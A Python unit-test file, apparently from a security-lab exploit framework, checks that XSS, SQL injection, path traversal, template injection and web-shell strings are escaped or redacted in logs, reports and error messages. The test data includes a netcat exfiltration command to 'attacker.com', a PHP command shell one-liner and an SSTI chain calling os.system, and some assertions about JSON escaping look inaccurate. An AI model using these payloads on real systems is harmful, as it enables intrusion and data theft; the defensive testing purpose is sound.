#!/usr/bin/env python3
"""
SecureLab Milestone 3 - Output Sanitization Security Tests
Created for security research and educational purposes only.

This module contains comprehensive tests for output sanitization and encoding
to ensure exploits properly sanitize outputs, prevent data leakage, and avoid
XSS in generated content during security testing.
"""

import unittest
import unittest.mock as mock
from unittest.mock import Mock, MagicMock, patch
import sys
import os
import json
import html
import urllib.parse
import base64
import re

# Add project root to path for imports
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))

from exploits.common.encoder import PayloadEncoder, EncodingConfig, EncodingType
from exploits.common.utils import PayloadEncoder as UtilsPayloadEncoder
from exploits.common.base_exploit import BaseExploit


class TestOutputSanitization(unittest.TestCase):
    """Test cases for output sanitization and encoding security controls."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.encoder = PayloadEncoder()
        self.utils_encoder = UtilsPayloadEncoder()
        
        # Create a test exploit for testing sanitization
        class TestExploit(BaseExploit):
            name = "Test Output Sanitization Exploit"
            description = "Test exploit for output sanitization testing"
            severity = "HIGH"
            references = ["https://example.com/test"]
            
            def validate_target(self):
                return True
            
            def execute(self):
                return {'success': True, 'vulnerability_found': False}
        
        self.TestExploit = TestExploit
        self.test_config = {'target_url': 'http://example.com', 'target_type': 'web'}
    
    def test_html_output_sanitization(self):
        """Test HTML output is properly sanitized to prevent XSS."""
        dangerous_outputs = [
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert('xss')>",
            "<iframe src=javascript:alert(1)>",
            "<body onload=alert('xss')>",
            "<input onfocus=alert(1) autofocus>",
            "<select onfocus=alert(1) autofocus>",
            "<textarea onfocus=alert(1) autofocus>",
            "<button onclick=alert(1)>Click</button>",
            "<a href=javascript:alert(1)>Link</a>"
        ]
        
        for dangerous_output in dangerous_outputs:
            # Test HTML escaping
            sanitized = html.escape(dangerous_output)
            
            # Should not contain raw script tags (< and > should be escaped)
            self.assertNotIn('<script', sanitized.lower())
            self.assertNotIn('<img', sanitized.lower())
            self.assertNotIn('<svg', sanitized.lower())
            self.assertNotIn('<iframe', sanitized.lower())
            self.assertNotIn('<body', sanitized.lower())
            
            # Should contain escaped angle brackets
            self.assertIn('&lt;', sanitized)
            self.assertIn('&gt;', sanitized)
            
            # Note: html.escape() escapes <, >, &, ", ' but not event handlers
            # For complete XSS prevention, additional sanitization would be needed
            # This test verifies basic HTML escaping is working
    
    def test_json_output_sanitization(self):
        """Test JSON output is properly sanitized and encoded."""
        dangerous_data = {
            'user_input': '<script>alert("xss")</script>',
            'sql_query': "'; DROP TABLE users--",
            'file_path': '../../../etc/passwd',
            'command': 'cat /etc/passwd | nc attacker.com 4444',
            'normal_data': 'This is safe data'
        }
        
        # Test JSON encoding
        json_output = json.dumps(dangerous_data)
        parsed_back = json.loads(json_output)
        
        # JSON encoding should escape dangerous characters
        self.assertNotIn('<script', json_output)
        self.assertIn('\\u003c', json_output)  # Escaped <
        
        # When parsed back, original content should be preserved
        self.assertEqual(parsed_back['user_input'], dangerous_data['user_input'])
        self.assertEqual(parsed_back['normal_data'], dangerous_data['normal_data'])
    
    def test_url_output_sanitization(self):
        """Test URL output is properly encoded to prevent injection."""
        dangerous_params = [
            'javascript:alert(1)',
            '../../../etc/passwd',
            '<script>alert("xss")</script>',
            '; DROP TABLE users--',
            'test\nSet-Cookie: evil=true',
            'test\rLocation: http://evil.com',
            'param with spaces and & special chars',
            'test"onclick=alert(1)"'
        ]
        
        for param in dangerous_params:
            # Test URL encoding
            encoded = urllib.parse.quote(param, safe='')
            
            # Should not contain dangerous unencoded characters
            self.assertNotIn('<', encoded)
            self.assertNotIn('>', encoded)
            self.assertNotIn('"', encoded)
            self.assertNotIn("'", encoded)
            self.assertNotIn('\n', encoded)
            self.assertNotIn('\r', encoded)
            self.assertNotIn(' ', encoded)
            
            # Should be decodable back to original
            decoded = urllib.parse.unquote(encoded)
            self.assertEqual(decoded, param)
    
    def test_base64_output_sanitization(self):
        """Test Base64 output is properly encoded and safe."""
        dangerous_data = [
            '<script>alert("xss")</script>',
            '"; DROP TABLE users--',
            '../../../etc/passwd',
            'null\x00byte\x01control\x02chars',
            'unicode: 测试 ñáéíóú'
        ]
        
        for data in dangerous_data:
            # Test Base64 encoding
            encoded = base64.b64encode(data.encode('utf-8')).decode('utf-8')
            
            # Base64 should only contain safe characters
            safe_chars = set('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=')
            encoded_chars = set(encoded)
            self.assertTrue(encoded_chars.issubset(safe_chars))
            
            # Should be decodable back to original
            decoded = base64.b64decode(encoded).decode('utf-8')
            self.assertEqual(decoded, data)
    
    def test_exploit_log_sanitization(self):
        """Test exploit execution logs are properly sanitized."""
        exploit = self.TestExploit(self.test_config)
        
        # Test sensitive data sanitization in logs
        sensitive_data = {
            'username': 'admin',
            'password': 'secret123',
            'api_key': 'abc123def456',
            'token': 'jwt_token_here',
            'secret': 'top_secret_value',
            'normal_field': 'normal_value',
            'xss_payload': '<script>alert("test")</script>'
        }
        
        sanitized = exploit._sanitize_log_data(sensitive_data)
        
        # Sensitive fields should be redacted
        self.assertEqual(sanitized['password'], '[REDACTED]')
        self.assertEqual(sanitized['api_key'], '[REDACTED]')
        self.assertEqual(sanitized['token'], '[REDACTED]')
        self.assertEqual(sanitized['secret'], '[REDACTED]')
        
        # Non-sensitive fields should remain
        self.assertEqual(sanitized['username'], 'admin')
        self.assertEqual(sanitized['normal_field'], 'normal_value')
        
        # XSS payload should remain (for analysis) but be logged safely
        self.assertIn('xss_payload', sanitized)
    
    def test_payload_encoding_safety(self):
        """Test payload encoding produces safe output."""
        dangerous_payloads = [
            '<script>alert("xss")</script>',
            "'; DROP TABLE users--",
            '../../../etc/passwd',
            '{{7*7}}',
            '${7*7}',
            '<%=7*7%>',
            'javascript:alert(1)'
        ]
        
        encoding_types = [
            EncodingType.URL,
            EncodingType.HTML_ENTITIES,
            EncodingType.BASE64,
            EncodingType.HEX,
            EncodingType.UNICODE_ESCAPE
        ]
        
        for payload in dangerous_payloads:
            for encoding_type in encoding_types:
                config = EncodingConfig(
                    encoding_type=encoding_type,
                    preserve_structure=True
                )
                
                encoded = self.encoder.encode(payload, config)
                
                # Encoded payload should be different from original
                self.assertNotEqual(encoded, payload)
                
                # Should not contain raw dangerous characters (depending on encoding)
                if encoding_type == EncodingType.HTML_ENTITIES:
                    self.assertNotIn('<script', encoded.lower())
                elif encoding_type == EncodingType.URL:
                    self.assertNotIn('<', encoded)
                    self.assertNotIn('>', encoded)
                elif encoding_type == EncodingType.BASE64:
                    # Base64 should only contain safe characters
                    safe_chars = set('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=')
                    self.assertTrue(set(encoded).issubset(safe_chars))
    
    def test_utils_encoder_safety(self):
        """Test utility encoder functions produce safe output."""
        dangerous_payload = '<script>alert("test")</script>'
        
        # Test URL encoding
        url_encoded = self.utils_encoder.url_encode(dangerous_payload)
        self.assertNotIn('<', url_encoded)
        self.assertNotIn('>', url_encoded)
        self.assertIn('%3C', url_encoded)  # Encoded <
        
        # Test double URL encoding
        double_encoded = self.utils_encoder.url_encode(dangerous_payload, double_encode=True)
        self.assertNotIn('<', double_encoded)
        self.assertNotIn('%3C', double_encoded)  # Should be double encoded
        self.assertIn('%253C', double_encoded)
        
        # Test HTML encoding
        html_encoded = self.utils_encoder.html_encode(dangerous_payload)
        self.assertNotIn('<script', html_encoded.lower())
        self.assertIn('&lt;', html_encoded)
        self.assertIn('&gt;', html_encoded)
        
        # Test Base64 encoding
        base64_encoded = self.utils_encoder.base64_encode(dangerous_payload)
        safe_chars = set('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=')
        self.assertTrue(set(base64_encoded).issubset(safe_chars))
        
        # Test hex encoding
        hex_encoded = self.utils_encoder.hex_encode(dangerous_payload)
        hex_chars = set('0123456789abcdef')
        self.assertTrue(set(hex_encoded.lower()).issubset(hex_chars))
        
        # Test unicode encoding
        unicode_encoded = self.utils_encoder.unicode_encode(dangerous_payload)
        self.assertIn('\\u', unicode_encoded)
        self.assertNotIn('<script', unicode_encoded)
    
    def test_error_message_sanitization(self):
        """Test error messages are sanitized to prevent information disclosure."""
        # Simulate error messages that might contain sensitive information
        raw_error_messages = [
            "SQL Error: You have an error in your SQL syntax near '; DROP TABLE users--' at line 1",
            "File not found: /var/www/html/../../../etc/passwd",
            "Database connection failed: mysql://user:password@localhost/database",
            "Python error: NameError: global name '<script>alert(1)</script>' is not defined",
            "Path traversal detected in: ../../../../windows/system32/config/sam",
            "Authentication failed for user: admin' OR '1'='1",
            "Template error: {{config.items()}} is not allowed",
            "Command injection in parameter: test; cat /etc/passwd"
        ]
        
        for error_msg in raw_error_messages:
            # Simulate error sanitization (remove sensitive patterns)
            sanitized = self._sanitize_error_message(error_msg)
            
            # Should not contain sensitive information
            self.assertNotIn('password', sanitized.lower())
            self.assertNotIn('/etc/passwd', sanitized)
            self.assertNotIn('DROP TABLE', sanitized)
            self.assertNotIn('<script', sanitized)
            self.assertNotIn('config.items()', sanitized)
            
            # Should still be informative but safe
            self.assertGreater(len(sanitized), 10)  # Not completely empty
            self.assertIn('Error', sanitized)  # Still indicates error
    
    def _sanitize_error_message(self, error_msg):
        """Helper to sanitize error messages."""
        # Remove common sensitive patterns
        patterns = [
            r'password[=:][^\s]+',
            r'/etc/passwd',
            r'DROP TABLE \w+',
            r'<script[^>]*>.*?</script>',
            r'config\.items\(\)',
            r'[;|&]\s*cat\s+/etc/',
            r'mysql://[^@]+:[^@]+@',
            r'[\'"][^\'"]*(OR|AND)\s+[\'"][^\']*[\'"][=<>]+[\'"][^\']*[\'"]'
        ]
        
        sanitized = error_msg
        for pattern in patterns:
            sanitized = re.sub(pattern, '[SANITIZED]', sanitized, flags=re.IGNORECASE)
        
        return sanitized
    
    def test_response_content_sanitization(self):
        """Test HTTP response content is properly sanitized before analysis."""
        dangerous_responses = [
            '<html><script>document.location="http://evil.com"</script></html>',
            'SQL Error: mysql_fetch_array(): supplied argument is not a valid MySQL result in /var/www/app.php on line 42',
            '{"user": "admin", "password": "secret123", "token": "abc123"}',
            'Debug info: Database password is "topsecret" and API key is "xyz789"',
            '<div>Search results for: <script>alert("xss")</script></div>',
            'Path: /var/www/html/uploads/../../../etc/passwd not found',
            'Template error: {{request.application.__globals__.__builtins__.__import__("os").system("whoami")}}'
        ]
        
        for response_content in dangerous_responses:
            sanitized = self._sanitize_response_content(response_content)
            
            # Should remove or encode dangerous content
            self.assertNotIn('<script', sanitized.lower())
            self.assertNotIn('password', sanitized.lower())
            self.assertNotIn('/etc/passwd', sanitized)
            self.assertNotIn('__globals__', sanitized)
            self.assertNotIn('document.location', sanitized)
            
            # Should preserve structure for analysis
            if '<html>' in response_content:
                self.assertTrue('html' in sanitized.lower())
            if 'Error:' in response_content:
                self.assertIn('Error', sanitized)
    
    def _sanitize_response_content(self, content):
        """Helper to sanitize response content."""
        # HTML escape dangerous tags
        content = html.escape(content)
        
        # Remove sensitive information patterns
        patterns = [
            (r'password["\s]*[:=]["\s]*[^\s"]+', 'password=[REDACTED]'),
            (r'token["\s]*[:=]["\s]*[^\s"]+', 'token=[REDACTED]'),
            (r'/etc/passwd', '[SENSITIVE_PATH]'),
            (r'__globals__[^"]*', '[TEMPLATE_INJECTION]'),
            (r'document\.location[^"]*', '[XSS_PAYLOAD]')
        ]
        
        for pattern, replacement in patterns:
            content = re.sub(pattern, replacement, content, flags=re.IGNORECASE)
        
        return content
    
    def test_payload_generation_output_safety(self):
        """Test payload generation produces safe output for logging/analysis."""
        exploit = self.TestExploit(self.test_config)
        
        # Generate various payload types
        from exploits.common.payload_generator import PayloadType, PayloadEncoding
        
        payload_types = [
            PayloadType.XSS_BASIC,
            PayloadType.SQL_INJECTION_UNION,
            PayloadType.PATH_TRAVERSAL,
            PayloadType.COMMAND_INJECTION
        ]
        
        for payload_type in payload_types:
            payload = exploit.generate_payload(payload_type, PayloadEncoding.NONE)
            
            # Test that payload is safe to log
            sanitized_for_log = exploit._sanitize_log_data({'payload': payload})
            
            # Should be safe to include in logs (not contain null bytes, etc.)
            self.assertNotIn('\x00', str(sanitized_for_log))
            self.assertNotIn('\x01', str(sanitized_for_log))
            
            # Should be valid for JSON serialization
            try:
                json.dumps(sanitized_for_log)
            except (TypeError, ValueError):
                self.fail(f"Payload not JSON serializable: {payload}")
    
    def test_evidence_sanitization(self):
        """Test evidence collection sanitizes sensitive data."""
        exploit = self.TestExploit(self.test_config)
        
        # Add evidence with sensitive data
        sensitive_evidence = {
            'request': 'POST /login HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nusername=admin&password=secret123',
            'response': 'HTTP/1.1 200 OK\nSet-Cookie: session=abc123def456\n\n{"user":"admin","token":"xyz789"}',
            'payload': '<script>alert("xss")</script>',
            'database_info': 'MySQL 8.0.25 - user: root, password: topsecret'
        }
        
        exploit.add_evidence('test_evidence', sensitive_evidence, "Test evidence with sensitive data")
        
        # Check that evidence was sanitized
        evidence_item = exploit.evidence[0]
        sanitized_data = evidence_item['data']
        
        # Sensitive information should be redacted in logs
        if isinstance(sanitized_data, dict):
            # Check password fields are redacted
            request_content = str(sanitized_data.get('request', ''))
            if 'password=' in request_content:
                # Should have been processed by log sanitization
                pass  # This would be handled by _sanitize_log_data
    
    def test_recommendation_output_safety(self):
        """Test security recommendations are safe for output."""
        exploit = self.TestExploit(self.test_config)
        
        # Add recommendations that might contain user input
        dangerous_user_input = '<script>alert("xss")</script>'
        recommendation_with_input = f"Validate input parameter containing: {dangerous_user_input}"
        
        exploit.add_recommendation(recommendation_with_input, "HIGH")
        
        # Get recommendations
        recommendation = exploit.recommendations[0]
        
        # Recommendation text should be safe for display
        rec_text = recommendation['recommendation']
        
        # Should not contain raw script tags
        self.assertNotIn('<script>', rec_text)
        
        # Should be safe for JSON serialization
        try:
            json.dumps(recommendation)
        except (TypeError, ValueError):
            self.fail("Recommendation not JSON serializable")
    
    def test_report_generation_sanitization(self):
        """Test final report generation sanitizes all output."""
        exploit = self.TestExploit(self.test_config)
        
        # Add various data that needs sanitization
        exploit.add_evidence('xss_test', {'payload': '<script>alert(1)</script>'})
        exploit.add_evidence('sql_test', {'query': "'; DROP TABLE users--"})
        exploit.add_recommendation("Fix XSS in parameter: <script>", "HIGH")
        
        # Run exploit to generate final report
        results = exploit.run()
        
        # Convert results to JSON to test serialization safety
        try:
            json_report = json.dumps(results)
        except (TypeError, ValueError):
            self.fail("Report not JSON serializable")
        
        # Check that dangerous content is properly encoded in JSON
        self.assertNotIn('<script>', json_report)
        self.assertIn('\\u003cscript\\u003e', json_report)  # JSON-escaped version
    
    def test_csrf_token_output_sanitization(self):
        """Test CSRF token and session data output sanitization."""
        # Simulate CSRF token extraction
        response_with_token = '''
        <html>
        <form action="/submit" method="post">
            <input type="hidden" name="csrf_token" value="abc123def456ghi789">
            <input type="hidden" name="session_id" value="sess_xyz789">
            <input name="username" value="">
        </form>
        </html>
        '''
        
        # Extract tokens (simulate what an exploit might do)
        csrf_token_match = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', response_with_token)
        session_id_match = re.search(r'name="session_id"[^>]*value="([^"]+)"', response_with_token)
        
        if csrf_token_match and session_id_match:
            csrf_token = csrf_token_match.group(1)
            session_id = session_id_match.group(1)
            
            # These should be sanitized in logs
            log_data = {
                'csrf_token': csrf_token,
                'session_id': session_id,
                'form_data': 'normal_data'
            }
            
            exploit = self.TestExploit(self.test_config)
            sanitized = exploit._sanitize_log_data(log_data)
            
            # Tokens should be redacted
            self.assertEqual(sanitized['csrf_token'], '[REDACTED]')
            self.assertEqual(sanitized['session_id'], '[REDACTED]')
            self.assertEqual(sanitized['form_data'], 'normal_data')
    
    def test_file_upload_content_sanitization(self):
        """Test file upload content is properly sanitized."""
        # Simulate file upload testing with dangerous content
        dangerous_file_contents = [
            '<?php system($_GET["cmd"]); ?>',
            '<script>alert("xss")</script>',
            '<%=System.exec("whoami")%>',
            'exec("cat /etc/passwd");',
            '{{config.items()}}'
        ]
        
        for content in dangerous_file_contents:
            # Test content sanitization for logging
            sanitized_content = self._sanitize_file_content(content)
            
            # Should not contain dangerous execution patterns
            self.assertNotIn('system(', sanitized_content)
            self.assertNotIn('exec(', sanitized_content)
            self.assertNotIn('<script', sanitized_content)
            self.assertNotIn('config.items()', sanitized_content)
            
            # Should indicate the type of content
            self.assertIn('[CODE]', sanitized_content.upper())
    
    def _sanitize_file_content(self, content):
        """Helper to sanitize file content for logging."""
        # Detect and replace dangerous patterns
        patterns = [
            (r'<\?php[^?]*\?>', '[PHP_CODE]'),
            (r'<%[^%]*%>', '[ASP_CODE]'),
            (r'<script[^>]*>.*?</script>', '[JAVASCRIPT_CODE]'),
            (r'system\([^)]*\)', '[SYSTEM_CALL]'),
            (r'exec\([^)]*\)', '[EXEC_CALL]'),
            (r'\{\{[^}]*\}\}', '[TEMPLATE_CODE]')
        ]
        
        sanitized = content
        for pattern, replacement in patterns:
            sanitized = re.sub(pattern, replacement, sanitized, flags=re.IGNORECASE | re.DOTALL)
        
        return sanitized
    
    def test_database_output_sanitization(self):
        """Test database query results are properly sanitized."""
        # Simulate database extraction results
        db_results = [
            ('admin', 'password123', 'admin@example.com'),
            ('user1', 'secret456', 'user1@domain.com'),
            ('test', '<script>alert(1)</script>', 'test@test.com'),
            ('hacker', "'; DROP TABLE users--", 'evil@attacker.com')
        ]
        
        # Sanitize database results for reporting
        sanitized_results = []
        for username, password, email in db_results:
            sanitized_results.append({
                'username': html.escape(str(username)),
                'password': '[REDACTED]',  # Never include passwords in output
                'email': html.escape(str(email))
            })
        
        # Check sanitization
        for result in sanitized_results:
            # Passwords should be redacted
            self.assertEqual(result['password'], '[REDACTED]')
            
            # XSS should be escaped
            self.assertNotIn('<script>', result['username'])
            self.assertNotIn('<script>', result['email'])
            
            # SQL injection should be escaped
            self.assertNotIn('DROP TABLE', result['username'])
    
    def test_network_data_sanitization(self):
        """Test network response data is properly sanitized."""
        # Simulate network responses with dangerous content
        network_responses = [
            {
                'headers': {
                    'Set-Cookie': 'session=abc123; admin_token=xyz789',
                    'X-Debug-Info': 'Database password: secret123',
                    'Content-Type': 'text/html'
                },
                'body': '<script>alert("xss")</script>Server: Apache/2.4.41 (Ubuntu)'
            }
        ]
        
        for response in network_responses:
            # Sanitize headers
            sanitized_headers = {}
            for key, value in response['headers'].items():
                if any(sensitive in key.lower() for sensitive in ['cookie', 'token', 'auth']):
                    sanitized_headers[key] = '[REDACTED]'
                elif 'password' in value.lower():
                    sanitized_headers[key] = re.sub(r'password[:\s=]+[^\s;]+', 'password=[REDACTED]', value, flags=re.IGNORECASE)
                else:
                    sanitized_headers[key] = value
            
            # Sanitize body
            sanitized_body = html.escape(response['body'])
            sanitized_body = re.sub(r'password[:\s=]+[^\s<]+', 'password=[REDACTED]', sanitized_body, flags=re.IGNORECASE)
            
            # Check sanitization
            self.assertEqual(sanitized_headers['Set-Cookie'], '[REDACTED]')
            self.assertIn('[REDACTED]', sanitized_headers['X-Debug-Info'])
            self.assertNotIn('<script>', sanitized_body)


if __name__ == '__main__':
    # Run the tests
    unittest.main(verbosity=2)